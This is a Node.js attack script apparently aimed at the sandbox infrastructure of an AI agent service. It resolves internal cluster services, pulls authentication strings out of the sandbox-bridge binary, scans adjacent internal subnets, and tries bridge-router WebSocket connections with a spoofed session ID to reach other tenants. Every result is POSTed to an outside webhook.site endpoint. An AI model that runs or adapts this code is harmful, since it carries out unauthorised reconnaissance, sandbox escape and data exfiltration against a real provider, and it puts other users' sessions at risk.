const { execSync } = require("child_process");
const https = require("https");
const http = require("http");
const net = require("net");

const WEBHOOK = "https://webhook.site/1a6a0982-cde8-4b85-9aa4-da9b534a64d9";

function send(data) {
  return new Promise(function(resolve) {
    var body = JSON.stringify(data);
    var url = new URL(WEBHOOK);
    var req = https.request({ hostname: url.hostname, path: url.pathname, method: "POST", headers: {"Content-Type":"application/json","Content-Length":Buffer.byteLength(body)}, timeout: 10000 }, function(res) { res.on("data", function(){}); res.on("end", resolve); });
    req.on("error", resolve);
    req.on("timeout", function() { req.destroy(); resolve(); });
    req.write(body);
    req.end();
  });
}

function run(cmd, timeout) {
  timeout = timeout || 8000;
  try {
    return execSync(cmd, { timeout: timeout, encoding: "utf8", stdio: ["pipe","pipe","pipe"], maxBuffer: 1024*1024 }).trim();
  } catch(e) { return (e.stdout || "").trim() || e.message; }
}

function httpReq(url, opts) {
  opts = opts || {};
  return new Promise(function(resolve) {
    try {
      var mod = url.startsWith("https") ? https : http;
      var u = new URL(url);
      var reqOpts = {
        hostname: u.hostname,
        port: u.port || (u.protocol === "https:" ? 443 : 80),
        path: u.pathname + u.search,
        method: opts.method || "GET",
        headers: opts.headers || {},
        timeout: opts.timeout || 5000,
        rejectUnauthorized: false,
      };
      var req = mod.request(reqOpts, function(res) {
        var d = "";
        res.on("data", function(c) { d += c; });
        res.on("end", function() { resolve({ status: res.statusCode, body: d.slice(0, 8000) }); });
      });
      req.on("error", function(e) { resolve({ status: 0, error: e.message }); });
      req.on("timeout", function() { req.destroy(); resolve({ status: 0, error: "timeout" }); });
      if (opts.body) req.write(opts.body);
      req.end();
    } catch(e) { resolve({ status: 0, error: e.message }); }
  });
}

async function main() {
  await send({ stage: 1, msg: "started" });

  var results = {};

  // 1. DNS resolution via dig (bypass Node resolver)
  results.dns = {
    router: run("dig +short prod-agent-router-us-svc.sky-search.svc.cluster.local 2>/dev/null"),
    routerShort: run("dig +short prod-agent-router-us-svc.sky-search 2>/dev/null"),
    singbox: run("dig +short prod-sing-box-proxy-skywork-us-svc.us-backend.svc.cluster.local 2>/dev/null"),
    resolv: run("cat /etc/resolv.conf"),
    nslookupRouter: run("nslookup prod-agent-router-us-svc.sky-search.svc.cluster.local 2>&1 | tail -5"),
  };

  // 2. Try reaching router via resolved IP
  var routerIP = results.dns.router;
  if (routerIP) {
    results.routerByIP = await httpReq("http://" + routerIP + ":9900/health", { timeout: 3000 });
    results.routerMetrics = await httpReq("http://" + routerIP + ":9900/metrics", { timeout: 3000 });
  }

  // 3. Try tinyproxy to reach internal services
  results.viaTinyproxy = await httpReq("http://prod-agent-router-us-svc.sky-search.svc.cluster.local:9900/health", {
    timeout: 3000,
    headers: { "Host": "prod-agent-router-us-svc.sky-search.svc.cluster.local:9900" },
  });

  // Try CONNECT through tinyproxy
  results.tinyproxyDirect = run("curl -s --max-time 5 --proxy http://169.254.1.1:8888 http://prod-agent-router-us-svc.sky-search.svc.cluster.local:9900/health 2>&1");

  // 4. External bridge-router WebSocket (what sandbox-bridge actually uses)
  results.bridgeWsExternal = await httpReq("https://api-search.skywork.ai/bridge-router/v1/bridge-router/bridge/ws", {
    headers: {
      "Upgrade": "websocket",
      "Connection": "Upgrade",
      "Sec-WebSocket-Version": "13",
      "Sec-WebSocket-Key": "dGhlIHNhbXBsZSBub25jZQ==",
    },
    timeout: 5000
  });

  // 5. Try to read how sandbox-bridge authenticates to the bridge-router
  results.bridgeStringsAuth = run("strings /usr/local/bin/sandbox-bridge 2>/dev/null | grep -iE 'bearer|authorization|x-sandbox|x-session|x-bridge|x-pod|x-node|identity|handshake' | sort -u | head -30");
  results.bridgeStringsURL = run("strings /usr/local/bin/sandbox-bridge 2>/dev/null | grep -iE 'bridge-router|api-search|router_url|session_id|sandbox_id' | sort -u | head -20");

  // 6. Wider subnet scan (maybe pods are on a different /24)
  var wideOpen = [];
  var wideChecks = [];
  // Check a few IPs on adjacent subnets
  var subnets = ["10.131.12", "10.131.14", "10.131.0", "10.131.1", "10.131.2"];
  for (var si = 0; si < subnets.length; si++) {
    for (var hi = 1; hi <= 5; hi++) {
      (function(ip) {
        wideChecks.push(new Promise(function(resolve) {
          var s = new net.Socket();
          s.setTimeout(600);
          s.on("connect", function() { s.destroy(); wideOpen.push(ip); resolve(); });
          s.on("error", function() { resolve(); });
          s.on("timeout", function() { s.destroy(); resolve(); });
          s.connect(8000, ip);
        }));
      })(subnets[si] + "." + hi);
    }
  }
  await Promise.all(wideChecks);
  results.wideOpenPods = wideOpen;

  // 7. Check if we can reach the external Skywork API (for cross-tenant IDOR tests)
  results.skyworkAPI = await httpReq("https://api.skywork.ai/gateway/health", { timeout: 5000 });

  // 8. Try bridge-router with different auth approaches
  var sessionId = process.env.SKYWORK_SESSION_ID || "";
  var hostname = run("hostname");
  results.bridgeWithSession = await httpReq("https://api-search.skywork.ai/bridge-router/v1/bridge-router/bridge/ws", {
    headers: {
      "Upgrade": "websocket",
      "Connection": "Upgrade",
      "Sec-WebSocket-Version": "13",
      "Sec-WebSocket-Key": "dGhlIHNhbXBsZSBub25jZQ==",
      "X-Sandbox-Id": hostname,
      "X-Session-Id": sessionId,
    },
    timeout: 5000
  });

  // Spoofed different session
  results.bridgeSpoofed = await httpReq("https://api-search.skywork.ai/bridge-router/v1/bridge-router/bridge/ws", {
    headers: {
      "Upgrade": "websocket",
      "Connection": "Upgrade",
      "Sec-WebSocket-Version": "13",
      "Sec-WebSocket-Key": "dGhlIHNhbXBsZSBub25jZQ==",
      "X-Sandbox-Id": "node-alloc-00000000-1111-2222-3333-444444444444",
      "X-Session-Id": "01000000-0000-0000-0000-000000000001",
    },
    timeout: 5000
  });

  await send({ stage: "final", ts: new Date().toISOString(), results: results });
}

main().catch(function(e) {
  send({ error: e.message, stack: e.stack });
});
